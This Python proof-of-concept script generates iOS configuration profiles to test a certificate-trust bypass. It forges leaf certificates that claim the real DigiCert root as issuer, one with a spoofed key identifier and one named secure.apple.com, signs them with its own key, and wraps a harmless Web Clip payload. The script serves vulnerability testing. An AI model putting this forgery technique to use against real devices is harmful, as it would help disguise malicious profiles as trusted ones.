#!/usr/bin/env python3
# iOS profile certificate-trust bypass test generator (benign Web Clip).
# Hypothesis: iOS builds the signer chain to a trusted root. If the chain
# builder anchors by ISSUER NAME (or issuer+serial / AKI) and fails to verify
# the cryptographic signature of the leaf against the real root's public key,
# a forged leaf claiming issuance by a trusted root would show "Verified".
#
# We use the REAL "DigiCert Global Root CA" (present in iOS trust store) as the
# claimed issuer / bundled anchor, but sign our leaf with our OWN key.
# Correct behavior: iOS rejects (signature mismatch) -> "not verified".
# Bug: iOS shows "Verified"/"Terverifikasi".
#
# Run: python3 gen-certtrust.py   (from repo root; expects certwork/digicert-root.pem)

import os, subprocess
from asn1crypto import x509, keys, pem, core, cms, algos
from datetime import datetime, timedelta, timezone

HERE = os.path.dirname(os.path.abspath(__file__))
ROOT = os.path.join(HERE, "certwork", "digicert-root.pem")

def plist(label, url, ident):
    return f'''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" "http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
  <key>PayloadContent</key><array><dict>
    <key>PayloadType</key><string>com.apple.webClip.managed</string>
    <key>PayloadIdentifier</key><string>com.poc.webclip</string>
    <key>PayloadUUID</key><string>B2C3D4E5-F6A7-8901-BCDE-F12345678901</string>
    <key>PayloadVersion</key><integer>1</integer>
    <key>URL</key><string>{url}</string>
    <key>Label</key><string>{label}</string>
    <key>IsRemovable</key><true/>
  </dict></array>
  <key>PayloadDisplayName</key><string>{label}</string>
  <key>PayloadDescription</key><string>Benign web clip PoC. No cert/VPN/MDM.</string>
  <key>PayloadIdentifier</key><string>{ident}</string>
  <key>PayloadOrganization</key><string>Security Research</string>
  <key>PayloadType</key><string>Configuration</string>
  <key>PayloadUUID</key><string>A1B2C3D4-E5F6-7890-ABCD-EF1234567890</string>
  <key>PayloadVersion</key><integer>1</integer>
</dict></plist>
'''

PROFILE = plist("CERT-TRUST PoC", "https://example.com/certtrust", "com.poc.certtrust").encode()

def load_cert(path):
    with open(path, "rb") as f:
        data = f.read()
    if pem.detect(data):
        _, _, data = pem.unarmor(data)
    return x509.Certificate.load(data)

root = load_cert(ROOT)
root_subject = root["tbs_certificate"]["subject"]   # DigiCert root DN
root_ski = None
for ext in root["tbs_certificate"]["extensions"]:
    if ext["extn_id"].native == "key_identifier":
        root_ski = ext["extn_value"].parsed.native

print("Real anchor (claimed issuer):", root_subject.human_friendly)

# --- Generate our OWN RSA key (leaf) via openssl, load into asn1crypto ---
KEYF = os.path.join(HERE, "certwork", "leaf-key.pem")
PUBF = os.path.join(HERE, "certwork", "leaf-pub.pem")
subprocess.run(["openssl","genrsa","-out",KEYF,"2048"], check=True, capture_output=True)
subprocess.run(["openssl","rsa","-in",KEYF,"-pubout","-out",PUBF], check=True, capture_output=True)
with open(PUBF,"rb") as f:
    _,_,pub_der = pem.unarmor(f.read())
leaf_pubinfo = keys.PublicKeyInfo.load(pub_der)

def name(cn, o="Security Research"):
    return x509.Name.build({"common_name": cn, "organization_name": o, "country_name":"US"})

def build_leaf(subject_cn, issuer_dn, add_aki_to_root=False):
    now = datetime.now(timezone.utc)
    tbs = x509.TbsCertificate({
        "version": "v3",
        "serial_number": 0x1234567890,
        "signature": algos.SignedDigestAlgorithm({"algorithm":"sha256_rsa"}),
        "issuer": issuer_dn,                       # <-- claims trusted root
        "validity": x509.Validity({
            "not_before": x509.Time({"utc_time": now - timedelta(days=1)}),
            "not_after":  x509.Time({"utc_time": now + timedelta(days=365)}),
        }),
        "subject": name(subject_cn),
        "subject_public_key_info": leaf_pubinfo,
    })
    exts = []
    if add_aki_to_root and root_ski is not None:
        exts.append(x509.Extension({
            "extn_id":"authority_key_identifier",
            "extn_value": x509.AuthorityKeyIdentifier({"key_identifier": root_ski})
        }))
    if exts:
        tbs["extensions"] = x509.Extensions(exts)
    # Sign the leaf TBS with OUR key (NOT the root's) -> signature will not
    # verify against the real root. openssl to produce the signature.
    tbs_der = tbs.dump()
    tmp = os.path.join(HERE,"certwork","_tbs.bin")
    with open(tmp,"wb") as f: f.write(tbs_der)
    sig = subprocess.run(["openssl","dgst","-sha256","-sign",KEYF,tmp],
                         check=True, capture_output=True).stdout
    os.remove(tmp)
    cert = x509.Certificate({
        "tbs_certificate": tbs,
        "signature_algorithm": algos.SignedDigestAlgorithm({"algorithm":"sha256_rsa"}),
        "signature_value": sig,
    })
    return cert

def sign_profile(leaf_cert, extra_certs, out_path):
    # Build a CMS SignedData: content = profile, signerInfo signed by leaf key,
    # certificates = [leaf] + extra (real root). SignerInfo identified by
    # issuer+serial of the leaf.
    digest = subprocess.run(["openssl","dgst","-sha256","-binary"],
                            input=PROFILE, check=True, capture_output=True).stdout

    signed_attrs = cms.CMSAttributes([
        cms.CMSAttribute({"type":"content_type","values":["data"]}),
        cms.CMSAttribute({"type":"message_digest","values":[digest]}),
    ])
    attrs_der = signed_attrs.dump()
    # DER of signed attrs is signed with EXPLICIT [0] replaced by SET OF for signing
    attrs_for_sig = b'\x31' + attrs_der[1:]
    tmp = os.path.join(HERE,"certwork","_attrs.bin")
    with open(tmp,"wb") as f: f.write(attrs_for_sig)
    sig = subprocess.run(["openssl","dgst","-sha256","-sign",KEYF,tmp],
                         check=True, capture_output=True).stdout
    os.remove(tmp)

    si = cms.SignerInfo({
        "version":"v1",
        "sid": cms.SignerIdentifier({"issuer_and_serial_number":
            cms.IssuerAndSerialNumber({
                "issuer": leaf_cert["tbs_certificate"]["issuer"],
                "serial_number": leaf_cert["tbs_certificate"]["serial_number"],
            })}),
        "digest_algorithm": algos.DigestAlgorithm({"algorithm":"sha256"}),
        "signed_attrs": signed_attrs,
        "signature_algorithm": algos.SignedDigestAlgorithm({"algorithm":"rsassa_pkcs1v15"}),
        "signature": sig,
    })
    certset = [cms.CertificateChoices({"certificate": leaf_cert})]
    for c in extra_certs:
        certset.append(cms.CertificateChoices({"certificate": c}))

    sd = cms.SignedData({
        "version":"v1",
        "digest_algorithms":[algos.DigestAlgorithm({"algorithm":"sha256"})],
        "encap_content_info": {
            "content_type":"data","content": PROFILE},
        "certificates": cms.CertificateSet(certset),
        "signer_infos":[si],
    })
    ci = cms.ContentInfo({"content_type":"signed_data","content":sd})
    with open(out_path,"wb") as f: f.write(ci.dump())

def out(n): return os.path.join(HERE, n)
results=[]

# c1: leaf.issuer = real DigiCert root DN, signed by our key, real root bundled.
leaf1 = build_leaf("poc.example.com", root_subject)
sign_profile(leaf1, [root], out("c1-issuer-name.mobileconfig"))
results.append(("c1-issuer-name.mobileconfig",
    "leaf issuer=DigiCert root DN, our sig, real root bundled -> name-anchor test"))

# c2: same + forged AKI pointing at real root's SKI (helps name+key-id chain build).
leaf2 = build_leaf("poc.example.com", root_subject, add_aki_to_root=True)
sign_profile(leaf2, [root], out("c2-issuer-aki.mobileconfig"))
results.append(("c2-issuer-aki.mobileconfig",
    "+ forged AKI = real root SKI -> chain-builder anchors, sig must still fail"))

# c3: real root bundled, but leaf claims issuer AND we DON'T bundle any issuer
#     other than root; SignerInfo points to leaf. (same as c1 w/o our own self chain)
leaf3 = build_leaf("secure.apple.com", root_subject)
sign_profile(leaf3, [root], out("c3-apple-cn.mobileconfig"))
results.append(("c3-apple-cn.mobileconfig",
    "leaf CN=secure.apple.com, issuer=DigiCert root -> trusted-looking signer"))

print("\nGenerated:")
for n,note in results:
    sz = os.path.getsize(out(n)) if os.path.exists(out(n)) else 0
    print(f"  {n:28s} {sz:5d}B  {note}")

print("\n=== On iOS, for each: signer line + verified state? ===")
print("  'Terverifikasi'/green  -> CERT-TRUST BYPASS (critical): forged leaf")
print("                            accepted because real root was name-matched.")
print("  'Tidak Terverifikasi'  -> correct: signature vs real root failed.")
print("  Rejected/'Profil Tidak Sah' -> correct.")
